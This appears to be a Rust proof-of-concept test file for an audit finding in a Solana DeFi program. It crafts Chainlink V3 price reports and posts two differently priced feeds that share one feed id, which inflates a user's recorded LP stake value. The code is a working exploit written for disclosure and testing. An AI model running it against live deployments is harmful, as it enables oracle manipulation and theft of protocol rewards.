//! PoC for finding c45f8b (inflated LP stake value via oracle split-price).
//!
//! Root cause (confirmed in code): the custom price-feed parser
//! (`PriceFeed::check_and_get_price`) validates only the configured provider,
//! the feed id and per-feed heartbeat/freshness. It never checks the feed
//! account's stored `token` or `authority`, and never compares timestamps or
//! prices *across* the feed accounts supplied for a single valuation.
//!
//! Consequence: two independently-valid feed accounts that share one feed id
//! (the exact situation in production for e.g. SOL/WSOL, which share a single
//! price feed id) can carry two different, individually-fresh prices at the
//! same time. Because `set_prices_from_remaining_accounts` consumes whichever
//! feed account the caller supplies for each token slot, the same underlying
//! asset can be priced at two different values inside one instruction.
//!
//! Stage 1 (this test) proves the root cause at the instruction level against
//! the real audited `gmsol-store` program: it posts two genuine, individually
//! valid Chainlink Data Streams reports for the SAME feed id but with
//! different prices/timestamps, and shows both are simultaneously accepted and
//! stored on-chain with no cross-feed consistency check.

use std::time::{SystemTime, UNIX_EPOCH};

use gmsol_chainlink_datastreams::chainlink_data_streams_report::{
    feed_id::ID as ReportId, report::v3::ReportDataV3,
};
use gmsol_sdk::client::ops::OracleOps;
use gmsol_utils::oracle::PriceProviderKind;
use num_bigint::BigInt;
use solana_sdk::pubkey::Pubkey;

use crate::anchor_test::setup::{current_deployment, Deployment};
use gmsol_liquidity_provider as lp;
use gmsol_sdk::builders::liquidity_provider::{LpTokenKind, StakeLpTokenParams};
use gmsol_sdk::client::ops::liquidity_provider::LiquidityProviderOps;
use gmsol_sdk::client::pull_oracle::PullOraclePriceConsumer;
use gmsol_sdk::ops::ExchangeOps;
use gmsol_sdk::Client;
use gmsol_solana_utils::make_bundle_builder::MakeBundleBuilder;
use gmsol_solana_utils::signer::SignerRef;
use std::collections::HashMap;
use std::num::NonZeroU64;

/// Chainlink Data Streams feed id configured for the `fETH` token in the test
/// deployment (first two bytes `0x0003` select the V3 "crypto" report schema).
pub(crate) const ETH_CHAINLINK_FEED_ID: [u8; 32] = [
    0x00, 0x03, 0x59, 0x84, 0x3a, 0x54, 0x3e, 0xe2, 0xfe, 0x41, 0x4d, 0xc1, 0x4c, 0x7e, 0x79, 0x20,
    0xef, 0x10, 0xf4, 0x37, 0x29, 0x90, 0xb7, 0x9d, 0x63, 0x61, 0xcd, 0xc0, 0xdd, 0x1b, 0xa7, 0x82,
];

/// Build a full (uncompressed) Chainlink Data Streams V3 report blob that the
/// on-chain mock verifier will accept and the store will decode. `price_1e18`
/// is the benchmark/bid/ask price scaled by 1e18 (Data Streams V3 convention).
fn craft_full_report_v3(feed_id: [u8; 32], price_1e18: u128, ts: u32, expires_at: u32) -> Vec<u8> {
    let p = BigInt::from(price_1e18);
    let data = ReportDataV3 {
        feed_id: ReportId(feed_id),
        valid_from_timestamp: ts,
        observations_timestamp: ts,
        native_fee: BigInt::from(0u8),
        link_fee: BigInt::from(0u8),
        expires_at,
        benchmark_price: p.clone(),
        bid: p.clone(),
        ask: p,
    };
    let blob = data.abi_encode().expect("abi encode v3 report");

    // Wrap the report blob exactly as a real signed full-report payload:
    // 3 x 32-byte report-context words, a 32-byte ABI offset (= 128),
    // a 32-byte length word, then the report blob.
    let mut payload = Vec::with_capacity(96 + 64 + blob.len());
    payload.extend_from_slice(&[0u8; 96]);
    let mut offset = [0u8; 32];
    offset[24..32].copy_from_slice(&128u64.to_be_bytes());
    payload.extend_from_slice(&offset);
    let mut length = [0u8; 32];
    length[24..32].copy_from_slice(&(blob.len() as u64).to_be_bytes());
    payload.extend_from_slice(&length);
    payload.extend_from_slice(&blob);
    payload
}

pub(crate) fn now_unix() -> u32 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as u32
}

#[tokio::test]
async fn c45f8b_oracle_accepts_split_prices_for_one_feed_id() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c45f8b_split_price");
    let _enter = span.enter();

    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let verifier = &deployment.chainlink_verifier_program;
    let access_controller = &deployment.chainlink_access_controller;

    let feed_id = Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID);
    let feth = deployment.token("fETH").expect("fETH token must exist");

    // Two distinct PriceFeed PDAs (different `index`) for the SAME token and
    // the SAME feed id. An ordinary caller can pass either one for a token
    // whose configured feed id matches.
    let (rpc_a, feed_a) = keeper.initialize_price_feed(
        store,
        100,
        PriceProviderKind::ChainlinkDataStreams,
        &feth.address,
        &feed_id,
    );
    let sig = rpc_a.send().await?;
    tracing::info!(%feed_a, %sig, "initialized feed A (same feed id)");

    let (rpc_b, feed_b) = keeper.initialize_price_feed(
        store,
        101,
        PriceProviderKind::ChainlinkDataStreams,
        &feth.address,
        &feed_id,
    );
    let sig = rpc_b.send().await?;
    tracing::info!(%feed_b, %sig, "initialized feed B (same feed id)");

    let now = now_unix();
    let expires_at = now + 86_400;

    // Feed A: $147 observed 3s ago. Feed B: $153 observed 25s ago (both < 30s heartbeat).
    // Both reports are individually valid and genuinely formatted.
    let price_a: u128 = 147_000_000_000_000_000_000;
    let price_b: u128 = 153_000_000_000_000_000_000;
    let report_a = craft_full_report_v3(ETH_CHAINLINK_FEED_ID, price_a, now - 3, expires_at);
    let report_b = craft_full_report_v3(ETH_CHAINLINK_FEED_ID, price_b, now - 25, expires_at);

    let sig = keeper
        .update_price_feed_with_chainlink(store, &feed_a, verifier, access_controller, &report_a)?
        .send_without_preflight()
        .await?;
    tracing::info!(%feed_a, %sig, "posted report A ($147)");

    let sig = keeper
        .update_price_feed_with_chainlink(store, &feed_b, verifier, access_controller, &report_b)?
        .send_without_preflight()
        .await?;
    tracing::info!(%feed_b, %sig, "posted report B ($153)");

    let a = keeper.price_feed(&feed_a).await?.expect("feed A exists");
    let b = keeper.price_feed(&feed_b).await?.expect("feed B exists");

    tracing::info!(
        feed_a_id = %a.feed_id, feed_b_id = %b.feed_id,
        price_a = a.price.price, price_b = b.price.price,
        ts_a = a.price.ts, ts_b = b.price.ts,
        "read back both feeds"
    );

    // Core of the finding: identical feed id, divergent stored prices and
    // timestamps, both simultaneously present and individually valid.
    assert_eq!(
        a.feed_id, b.feed_id,
        "both feed accounts carry the identical feed id"
    );
    assert_ne!(
        a.price.price, b.price.price,
        "two different prices are stored for the same feed id with no cross-feed check"
    );
    assert_ne!(a.price.ts, b.price.ts, "the two valid prices are from different timestamps");

    tracing::info!(
        "c45f8b confirmed: store accepted two individually-valid prices \
         ({} vs {}) for one feed id with no cross-feed consistency check",
        a.price.price,
        b.price.price
    );

    Ok(())
}

/// USDT Chainlink Data Streams feed id configured for `USDH` in the test
/// deployment (matches `Deployment::USDT_CHAINLINK_FEED_ID`).
pub(crate) const USDT_CHAINLINK_FEED_ID: [u8; 32] = [
    0x00, 0x03, 0x28, 0x74, 0x07, 0x72, 0x16, 0x15, 0x59, 0x26, 0xe2, 0x6c, 0x15, 0x9c, 0x1c, 0x20,
    0xa5, 0x72, 0x92, 0x13, 0x71, 0xd9, 0xde, 0x60, 0x5f, 0xe9, 0x63, 0x3e, 0x48, 0xd1, 0x36, 0xf9,
];

/// Initialize a custom PriceFeed account for `token` with the given feed id and
/// index, then post a single valid Chainlink V3 report to it. Returns the feed
/// account address.
#[allow(clippy::too_many_arguments)]
pub(crate) async fn init_and_post_feed(
    client: &Client<SignerRef>,
    store: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    token: &Pubkey,
    feed_id_bytes: [u8; 32],
    index: u16,
    price_1e18: u128,
    ts: u32,
    expires_at: u32,
) -> eyre::Result<Pubkey> {
    let feed_id = Pubkey::new_from_array(feed_id_bytes);
    let (rpc, feed) = client.initialize_price_feed(
        store,
        index,
        PriceProviderKind::ChainlinkDataStreams,
        token,
        &feed_id,
    );
    rpc.send().await?;
    let report = craft_full_report_v3(feed_id_bytes, price_1e18, ts, expires_at);
    client
        .update_price_feed_with_chainlink(store, &feed, verifier, access_controller, &report)?
        .send_without_preflight()
        .await?;
    Ok(feed)
}

/// Stake `amount` of the GM token into a fresh position, supplying the given
/// (individually valid) fETH/USDH feed accounts, then read back and return the
/// on-chain recorded `staked_value_usd`.
#[allow(clippy::too_many_arguments)]
async fn stake_and_read(
    user: &Client<SignerRef>,
    keeper: &Client<SignerRef>,
    deployment: &Deployment,
    store: &Pubkey,
    lp_oracle: &Pubkey,
    gm_token: &Pubkey,
    controller_index: u64,
    position_id: u64,
    amount: NonZeroU64,
    feth_feed: Pubkey,
    usdh_feed: Pubkey,
) -> eyre::Result<u128> {
    let mut sb = user
        .stake_lp_token(StakeLpTokenParams {
            store,
            lp_token_kind: LpTokenKind::Gm,
            lp_token_mint: gm_token,
            oracle: lp_oracle,
            amount,
            controller_index,
            controller_address: None,
        })
        .with_position_id(position_id);

    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);
    sb.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    sb.build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;

    let global_state = deployment.liquidity_provider_global_state;
    let (controller, _) = Pubkey::find_program_address(
        &[
            lp::LP_TOKEN_CONTROLLER_SEED,
            global_state.as_ref(),
            gm_token.as_ref(),
            &controller_index.to_le_bytes(),
        ],
        &lp::ID,
    );
    let owner = user.payer();
    let (position, _) = Pubkey::find_program_address(
        &[
            lp::POSITION_SEED,
            controller.as_ref(),
            owner.as_ref(),
            &position_id.to_le_bytes(),
        ],
        &lp::ID,
    );
    let pos = keeper
        .account::<lp::Position>(&position)
        .await?
        .expect("stake position must exist");
    Ok(pos.staked_value_usd)
}

/// Stage 2 (dollar impact): the same GM stake is valued differently depending
/// on WHICH of two individually-valid same-feed-id fETH feeds the caller
/// supplies. This is the "inflated LP stake value" impact: an ordinary user
/// picks the higher valid price and records an inflated stake value (which
/// drives GT reward accrual), with every per-feed check (provider, feed id,
/// freshness) passing.
#[tokio::test]
async fn c45f8b_inflated_lp_stake_value_via_chosen_feed() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c45f8b_stake_inflation");
    let _enter = span.enter();

    let user = deployment.user_client(Deployment::DEFAULT_USER)?;
    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let oracle = &deployment.oracle();
    let lp_oracle = &deployment.liquidity_provider_oracle();
    let verifier = &deployment.chainlink_verifier_program;
    let ac = &deployment.chainlink_access_controller;
    let controller_index = 0u64;

    let gm_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH GM token must exist");

    // Only this test runs under the GMSOL_TEST filter, so mutating shared LP
    // config here is safe and isolates the stake-value delta as the only
    // variable (not the min-stake gate or staleness).
    keeper.update_min_stake_value(1)?.send().await?;
    keeper.set_pricing_staleness(600)?.send().await?;

    deployment
        .mint_or_transfer_to_user("fETH", Deployment::DEFAULT_USER, 10_000_000)
        .await?;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, 2_000_000_000)
        .await?;
    // Create the deposit FIRST so the feeds we post next carry a slot >= the
    // deposit's request slot (execute enforces InvalidOracleSlot otherwise).
    let (rpc, deposit) = user
        .create_deposit(store, gm_token)
        .long_token(600_000, None, None)
        .short_token(900_000_000, None, None)
        .build_with_address()
        .await?;
    let sig = rpc.send_without_preflight().await?;
    tracing::info!(%deposit, %sig, "created GM deposit");

    let now = now_unix();
    let expires_at = now + 86_400;

    // USDH feed at $1.
    let usdh_feed = init_and_post_feed(
        &keeper,
        store,
        verifier,
        ac,
        &deployment.token("USDH").unwrap().address,
        USDT_CHAINLINK_FEED_ID,
        110,
        1_000_000_000_000_000_000,
        now,
        expires_at,
    )
    .await?;

    // Two fETH feeds: SAME configured feed id, both fresh, $1500 vs $1560 (+4%).
    let feth_feed_lo = init_and_post_feed(
        &keeper,
        store,
        verifier,
        ac,
        &deployment.token("fETH").unwrap().address,
        ETH_CHAINLINK_FEED_ID,
        110,
        1_500_000_000_000_000_000_000,
        now,
        expires_at,
    )
    .await?;
    let feth_feed_hi = init_and_post_feed(
        &keeper,
        store,
        verifier,
        ac,
        &deployment.token("fETH").unwrap().address,
        ETH_CHAINLINK_FEED_ID,
        111,
        1_560_000_000_000_000_000_000,
        now,
        expires_at,
    )
    .await?;
    tracing::info!(%feth_feed_lo, %feth_feed_hi, %usdh_feed, "posted two valid same-feed-id fETH feeds ($1500 / $1560)");

    let mut deposit_map: HashMap<Pubkey, Pubkey> = HashMap::new();
    deposit_map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed_lo);
    deposit_map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);
    let mut ed = keeper.execute_deposit(store, oracle, &deposit, false);
    ed.process_feeds(PriceProviderKind::ChainlinkDataStreams, deposit_map)?;
    ed.build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    tracing::info!("executed GM deposit (minted GM tokens)");

    let stake_amount = NonZeroU64::new(1_000_000).unwrap();

    // Stake the SAME GM amount twice, choosing a different (valid) fETH feed.
    let value_lo = stake_and_read(
        &user, &keeper, &deployment, store, lp_oracle, gm_token, controller_index, 7_700_001,
        stake_amount, feth_feed_lo, usdh_feed,
    )
    .await?;
    let value_hi = stake_and_read(
        &user, &keeper, &deployment, store, lp_oracle, gm_token, controller_index, 7_700_002,
        stake_amount, feth_feed_hi, usdh_feed,
    )
    .await?;

    tracing::info!(
        value_lo,
        value_hi,
        "recorded staked_value_usd (1e20) for identical GM amount under two valid same-feed-id prices"
    );

    assert!(
        value_hi > value_lo,
        "choosing the higher of two valid same-feed-id prices must inflate recorded stake value: hi={value_hi} lo={value_lo}"
    );

    let pct = (value_hi - value_lo) as f64 / value_lo as f64 * 100.0;
    tracing::info!(
        "c45f8b impact confirmed: identical GM stake valued {:.2}% higher ({} vs {}) purely by choosing which valid feed account to pass",
        pct,
        value_hi,
        value_lo
    );

    Ok(())
}
